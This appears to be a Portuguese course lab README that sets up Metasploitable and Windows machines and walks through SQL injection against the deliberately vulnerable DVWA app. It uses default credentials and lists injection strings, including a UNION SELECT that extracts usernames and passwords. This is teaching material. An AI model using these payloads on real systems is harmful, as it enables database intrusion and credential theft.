# SI-Lab1

# Apresentação

[Link da Apresentação](https://youtu.be/hTiVISF1Rp8)

# Máquinas

## Maquina 1 (vítima) - Metasploitable: 
sudo ifconfig eth0 192.168.1.10 netmask 255.255.255.0 up<br>

## Máquina 2 (vítima) - Windows:
192.168.1.12/24<br>

# Ataque
(dentro do Windows)<br>
(abrir no navegador)<br>
http://192.168.1.10/DVWA<br>
(logar com "admin" e "password")<br>
DVWA Security<br>
(definir em low)<br>
SQL Injection<br>

## Testes
'<br>
1' AND 1=1 #<br>
1' AND 1=2 #<br>
' UNION SELECT user, password FROM users #<br>
